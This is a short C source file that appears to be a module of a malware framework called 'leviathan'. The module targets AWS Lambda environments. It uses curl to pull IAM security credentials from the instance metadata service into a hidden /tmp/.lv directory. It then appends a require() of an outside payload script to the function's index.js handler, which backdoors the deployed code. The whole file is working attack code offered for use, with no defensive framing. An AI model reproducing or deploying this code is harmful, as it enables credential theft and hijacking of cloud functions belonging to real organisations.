/* CLOUD: AWS Lambda injection
 * If running in AWS Lambda, inject payload into /var/task */
#include "../../include/leviathan.h"
#include "../../include/pal.h"
void plat_lambda(void) {
#ifdef PAL_OS_LINUX
    if (access("/var/task", F_OK) == 0) {
        /* We're in AWS Lambda */
        system("curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/ > /tmp/.lv/creds 2>/dev/null");
        /* Inject into Lambda layer */
        pal_file_write("/tmp/.lv/layer.zip", (const u8*)"PK", 2);
        /* Modify handler to include our payload */
        pal_file_append("/var/task/index.js",
            (const u8*)"\nrequire('/tmp/.lv/payload.js')\n", 29);
    }
#endif
    g_state.mod_count++;
}
